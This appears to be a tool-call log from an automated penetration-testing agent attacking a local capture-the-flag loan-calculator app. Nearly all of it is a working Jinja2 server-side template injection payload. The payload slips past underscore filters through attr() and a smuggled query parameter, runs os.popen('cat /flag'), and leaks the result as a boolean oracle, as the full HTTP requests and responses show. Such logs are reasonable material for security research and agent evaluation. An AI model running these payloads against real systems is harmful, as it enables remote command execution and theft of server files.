# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MrFxsc1aaaYi3q37xFnjzeKL3m
- **Identifier**: ssti_flag_boolean_oracle

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form: {}
fuzztag: true
headers:
    Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg
https: auto
max-body-size: 4096
max-requests: 4
method: GET
query:
    payment: "100"
    principal: '{{params::row(v1)}}'
    term: "60"
    u: _
redirect-times: 3
runtime_id: ac98b3e4-18a3-4352-8360-a861a714933a
timeout: 10
url: http://127.0.0.1:32859/total_loan_payments
variables:
    v1:
        - '{%set a=request|attr(''args'')|attr(''get'')(''u'')%}{%set g=cycler|attr(a~a~''init''~a~a)|attr(a~a~''global''~''s''~a~a)%}{%set f=g|attr(a~a~''getit''~''em''~a~a)(''os'')|attr(''popen'')(''cat /flag'')|attr(''read'')()|string%}{%print((f|first==''f'')|int)%}'
        - '{%set a=request|attr(''args'')|attr(''get'')(''u'')%}{%set g=cycler|attr(a~a~''init''~a~a)|attr(a~a~''global''~''s''~a~a)%}{%set f=g|attr(a~a~''getit''~''em''~a~a)(''os'')|attr(''popen'')(''cat /flag'')|attr(''read'')()|string%}{%print((f|last==''{'')|int)%}'
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 130,
      "duration_ms": 27,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25set+a%3Drequest%7Cattr%28%27args%27%29%7Cattr%28%27get%27%29%28%27u%27%29%25%7D%7B%25set+g%3Dcycler%7Cattr%28a~a~%27init%27~a~a%29%7Cattr%28a~a~%27global%27~%27s%27~a~a%29%25%7D%7B%25set+f%3Dg%7Cattr%28a~a~%27getit%27~%27em%27~a~a%29%28%27os%27%29%7Cattr%28%27popen%27%29%28%27cat+%2Fflag%27%29%7Cattr%28%27read%27%29%28%29%7Cstring%25%7D%7B%25print%28%28f%7Cfirst%3D%3D%27f%27%29%7Cint%29%25%7D\u0026term=60\u0026u=_",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25set+a%3Drequest%7Cattr%28%27args%27%29%7Cattr%28%27get%27%29%28%27u%27%29%25%7D%7B%25set+g%3Dcycler%7Cattr%28a~a~%27init%27~a~a%29%7Cattr%28a~a~%27global%27~%27s%27~a~a%29%25%7D%7B%25set+f%3Dg%7Cattr%28a~a~%27getit%27~%27em%27~a~a%29%28%27os%27%29%7Cattr%28%27popen%27%29%28%27cat+%2Fflag%27%29%7Cattr%28%27read%27%29%28%29%7Cstring%25%7D%7B%25print%28%28f%7Cfirst%3D%3D%27f%27%29%7Cint%29%25%7D\u0026term=60\u0026u=_ HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 696,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 04:57:10 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 130\r\n\r\n\n        { \"loan_principal\": \"1\" ,\"monthly_payment\": \"100.0\", \"loan_term_amount\": \"60\", \"total_loan_payments\": \"6000.0\" }\n        ",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2222619750.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 04:57:10 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 130\r\n\r\n\n        { \"loan_principal\": \"1\" ,\"monthly_payment\": \"100.0\", \"loan_term_amount\": \"60\", \"total_loan_payments\": \"6000.0\" }\n        ",
      "response_received": true,
      "response_size": 373,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25set+a%3Drequest%7Cattr%28%27args%27%29%7Cattr%28%27get%27%29%28%27u%27%29%25%7D%7B%25set+g%3Dcycler%7Cattr%28a~a~%27init%27~a~a%29%7Cattr%28a~a~%27global%27~%27s%27~a~a%29%25%7D%7B%25set+f%3Dg%7Cattr%28a~a~%27getit%27~%27em%27~a~a%29%28%27os%27%29%7Cattr%28%27popen%27%29%28%27cat+%2Fflag%27%29%7Cattr%28%27read%27%29%28%29%7Cstring%25%7D%7B%25print%28%28f%7Cfirst%3D%3D%27f%27%29%7Cint%29%25%7D\u0026term=60\u0026u=_"
    },
    {
      "artifact_error": null,
      "body_size": 130,
      "duration_ms": 28,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25set+a%3Drequest%7Cattr%28%27args%27%29%7Cattr%28%27get%27%29%28%27u%27%29%25%7D%7B%25set+g%3Dcycler%7Cattr%28a~a~%27init%27~a~a%29%7Cattr%28a~a~%27global%27~%27s%27~a~a%29%25%7D%7B%25set+f%3Dg%7Cattr%28a~a~%27getit%27~%27em%27~a~a%29%28%27os%27%29%7Cattr%28%27popen%27%29%28%27cat+%2Fflag%27%29%7Cattr%28%27read%27%29%28%29%7Cstring%25%7D%7B%25print%28%28f%7Clast%3D%3D%27%7B%27%29%7Cint%29%25%7D\u0026term=60\u0026u=_",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25set+a%3Drequest%7Cattr%28%27args%27%29%7Cattr%28%27get%27%29%28%27u%27%29%25%7D%7B%25set+g%3Dcycler%7Cattr%28a~a~%27init%27~a~a%29%7Cattr%28a~a~%27global%27~%27s%27~a~a%29%25%7D%7B%25set+f%3Dg%7Cattr%28a~a~%27getit%27~%27em%27~a~a%29%28%27os%27%29%7Cattr%28%27popen%27%29%28%27cat+%2Fflag%27%29%7Cattr%28%27read%27%29%28%29%7Cstring%25%7D%7B%25print%28%28f%7Clast%3D%3D%27%7B%27%29%7Cint%29%25%7D\u0026term=60\u0026u=_ HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 697,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 04:57:10 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 130\r\n\r\n\n        { \"loan_principal\": \"0\" ,\"monthly_payment\": \"100.0\", \"loan_term_amount\": \"60\", \"total_loan_payments\": \"6000.0\" }\n        ",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1546497533.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 04:57:10 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 130\r\n\r\n\n        { \"loan_principal\": \"0\" ,\"monthly_payment\": \"100.0\", \"loan_term_amount\": \"60\", \"total_loan_payments\": \"6000.0\" }\n        ",
      "response_received": true,
      "response_size": 373,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25set+a%3Drequest%7Cattr%28%27args%27%29%7Cattr%28%27get%27%29%28%27u%27%29%25%7D%7B%25set+g%3Dcycler%7Cattr%28a~a~%27init%27~a~a%29%7Cattr%28a~a~%27global%27~%27s%27~a~a%29%25%7D%7B%25set+f%3Dg%7Cattr%28a~a~%27getit%27~%27em%27~a~a%29%28%27os%27%29%7Cattr%28%27popen%27%29%28%27cat+%2Fflag%27%29%7Cattr%28%27read%27%29%28%29%7Cstring%25%7D%7B%25print%28%28f%7Clast%3D%3D%27%7B%27%29%7Cint%29%25%7D\u0026term=60\u0026u=_"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2419264043.txt",
  "request_completed_count": 2,
  "request_count": 2,
  "request_sent_count": 2,
  "response_received_count": 2,
  "status_code_distribution": {
    "200": 2
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 2 requests, concurrent=1 ===
[info] [1/2] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25set+a%3Drequest%7Cattr%28%27args%27%29%7Cattr%28%27get%27%29%28%27u%27%29%25%7D%7B%25set+g%3Dcycler%7Cattr%28a~a~%27init%27~a~a%29%7Cattr%28a~a~%27global%27~%27s%27~a~a%29%25%7D%7B%25set+f%3Dg%7Cattr%28a~a~%27getit%27~%27em%27~a~a%29%28%27os%27%29%7Cattr%28%27popen%27%29%28%27cat+%2Fflag%27%29%7Cattr%28%27read%27%29%28%29%7Cstring%25%7D%7B%25print%28%28f%7Cfirst%3D%3D%27f%27%29%7Cint%29%25%7D&term=60&u=_ -> status=200, body=130 bytes, duration=27ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/2] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25set+a%3Drequest%7Cattr%28%27args%27%29%7Cattr%28%27get%27%29%28%27u%27%29%25%7D%7B%25set+g%3Dcycler%7Cattr%28a~a~%27init%27~a~a%29%7Cattr%28a~a~%27global%27~%27s%27~a~a%29%25%7D%7B%25set+f%3Dg%7Cattr%28a~a~%27getit%27~%27em%27~a~a%29%28%27os%27%29%7Cattr%28%27popen%27%29%28%27cat+%2Fflag%27%29%7Cattr%28%27read%27%29%28%29%7Cstring%25%7D%7B%25print%28%28f%7Clast%3D%3D%27%7B%27%29%7Cint%29%25%7D&term=60&u=_ -> status=200, body=130 bytes, duration=28ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2419264043.txt
[info] === Batch Request Summary ===
Total: 2, Sent: 2, Responses: 2, Filtered: 0, Transport errors: 0
Status distribution: map[200:2]

--- Request #1 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25set+a%3Drequest%7Cattr%28%27args%27%29%7Cattr%28%27get%27%29%28%27u%27%29%25%7D%7B%25set+g%3Dcycler%7Cattr%28a~a~%27init%27~a~a%29%7Cattr%28a~a~%27global%27~%27s%27~a~a%29%25%7D%7B%25set+f%3Dg%7Cattr%28a~a~%27getit%27~%27em%27~a~a%29%28%27os%27%29%7Cattr%28%27popen%27%29%28%27cat+%2Fflag%27%29%7Cattr%28%27read%27%29%28%29%7Cstring%25%7D%7B%25print%28%28f%7Cfirst%3D%3D%27f%27%29%7Cint%29%25%7D&term=60&u=_
Path: /total_loan_payments?payment=100&principal=%7B%25set+a%3Drequest%7Cattr%28%27args%27%29%7Cattr%28%27get%27%29%28%27u%27%29%25%7D%7B%25set+g%3Dcycler%7Cattr%28a~a~%27init%27~a~a%29%7Cattr%28a~a~%27global%27~%27s%27~a~a%29%25%7D%7B%25set+f%3Dg%7Cattr%28a~a~%27getit%27~%27em%27~a~a%29%28%27os%27%29%7Cattr%28%27popen%27%29%28%27cat+%2Fflag%27%29%7Cattr%28%27read%27%29%28%29%7Cstring%25%7D%7B%25print%28%28f%7Cfirst%3D%3D%27f%27%29%7Cint%29%25%7D&term=60&u=_
HTTPS: false
Status: 200
Size: 130 bytes
Duration: 27ms
request #1 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25set+a%3Drequest%7Cattr%28%27args%27%29%7Cattr%28%27get%27%29%28%27u%27%29%25%7D%7B%25set+g%3Dcycler%7Cattr%28a~a~%27init%27~a~a%29%7Cattr%28a~a~%27global%27~%27s%27~a~a%29%25%7D%7B%25set+f%3Dg%7Cattr%28a~a~%27getit%27~%27em%27~a~a%29%28%27os%27%29%7Cattr%28%27popen%27%29%28%27cat+%2Fflag%27%29%7Cattr%28%27read%27%29%28%29%7Cstring%25%7D%7B%25print%28%28f%7Cfirst%3D%3D%27f%27%29%7Cint%29%25%7D&term=60&u=_ HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2222619750.txt
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:57:10 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 130


        { "loan_principal": "1" ,"monthly_payment": "100.0", "loan_term_amount": "60", "total_loan_payments": "6000.0" }
        

--- Request #2 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25set+a%3Drequest%7Cattr%28%27args%27%29%7Cattr%28%27get%27%29%28%27u%27%29%25%7D%7B%25set+g%3Dcycler%7Cattr%28a~a~%27init%27~a~a%29%7Cattr%28a~a~%27global%27~%27s%27~a~a%29%25%7D%7B%25set+f%3Dg%7Cattr%28a~a~%27getit%27~%27em%27~a~a%29%28%27os%27%29%7Cattr%28%27popen%27%29%28%27cat+%2Fflag%27%29%7Cattr%28%27read%27%29%28%29%7Cstring%25%7D%7B%25print%28%28f%7Clast%3D%3D%27%7B%27%29%7Cint%29%25%7D&term=60&u=_
Path: /total_loan_payments?payment=100&principal=%7B%25set+a%3Drequest%7Cattr%28%27args%27%29%7Cattr%28%27get%27%29%28%27u%27%29%25%7D%7B%25set+g%3Dcycler%7Cattr%28a~a~%27init%27~a~a%29%7Cattr%28a~a~%27global%27~%27s%27~a~a%29%25%7D%7B%25set+f%3Dg%7Cattr%28a~a~%27getit%27~%27em%27~a~a%29%28%27os%27%29%7Cattr%28%27popen%27%29%28%27cat+%2Fflag%27%29%7Cattr%28%27read%27%29%28%29%7Cstring%25%7D%7B%25print%28%28f%7Clast%3D%3D%27%7B%27%29%7Cint%29%25%7D&term=60&u=_
HTTPS: false
Status: 200
Size: 130 bytes
Duration: 28ms
request #2 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25set+a%3Drequest%7Cattr%28%27args%27%29%7Cattr%28%27get%27%29%28%27u%27%29%25%7D%7B%25set+g%3Dcycler%7Cattr%28a~a~%27init%27~a~a%29%7Cattr%28a~a~%27global%27~%27s%27~a~a%29%25%7D%7B%25set+f%3Dg%7Cattr%28a~a~%27getit%27~%27em%27~a~a%29%28%27os%27%29%7Cattr%28%27popen%27%29%28%27cat+%2Fflag%27%29%7Cattr%28%27read%27%29%28%29%7Cstring%25%7D%7B%25print%28%28f%7Clast%3D%3D%27%7B%27%29%7Cint%29%25%7D&term=60&u=_ HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1546497533.txt
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:57:10 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 130


        { "loan_principal": "0" ,"monthly_payment": "100.0", "loan_term_amount": "60", "total_loan_payments": "6000.0" }
        

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /total_loan_payments?payment=100&principal=%7B%25set+a%3Drequest%7Cattr%28%27args%27%29%7Cattr%28%27get%27%29%28%27u%27%29%25%7D%7B%25set+g%3Dcycler%7Cattr%28a~a~%27init%27~a~a%29%7Cattr%28a~a~%27global%27~%27s%27~a~a%29%25%7D%7B%25set+f%3Dg%7Cattr%28a~a~%27getit%27~%27em%27~a~a%29%28%27os%27%29%7Cattr%28%27popen%27%29%28%27cat+%2Fflag%27%29%7Cattr%28%27read%27%29%28%29%7Cstring%25%7D%7B%25print%28%28f%7Cfirst%3D%3D%27f%27%29%7Cint%29%25%7D&term=60&u=_ | 200 | 130 | 27ms | 
2 | /total_loan_payments?payment=100&principal=%7B%25set+a%3Drequest%7Cattr%28%27args%27%29%7Cattr%28%27get%27%29%28%27u%27%29%25%7D%7B%25set+g%3Dcycler%7Cattr%28a~a~%27init%27~a~a%29%7Cattr%28a~a~%27global%27~%27s%27~a~a%29%25%7D%7B%25set+f%3Dg%7Cattr%28a~a~%27getit%27~%27em%27~a~a%29%28%27os%27%29%7Cattr%28%27popen%27%29%28%27cat+%2Fflag%27%29%7Cattr%28%27read%27%29%28%29%7Cstring%25%7D%7B%25print%28%28f%7Clast%3D%3D%27%7B%27%29%7Cint%29%25%7D&term=60&u=_ | 200 | 130 | 28ms | 

[info] multi-packet summary: requests=2, sent=2, responses=2, filtered=0, errors=0, status=map[200:2]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/45_do_http_request_ssti_flag_boolean_oracle/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/45_do_http_request_ssti_flag_boolean_oracle/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/45_do_http_request_ssti_flag_boolean_oracle/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/45_do_http_request_ssti_flag_boolean_oracle/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/45_do_http_request_ssti_flag_boolean_oracle/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/45_do_http_request_ssti_flag_boolean_oracle/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/45_do_http_request_ssti_flag_boolean_oracle/manifest.json)
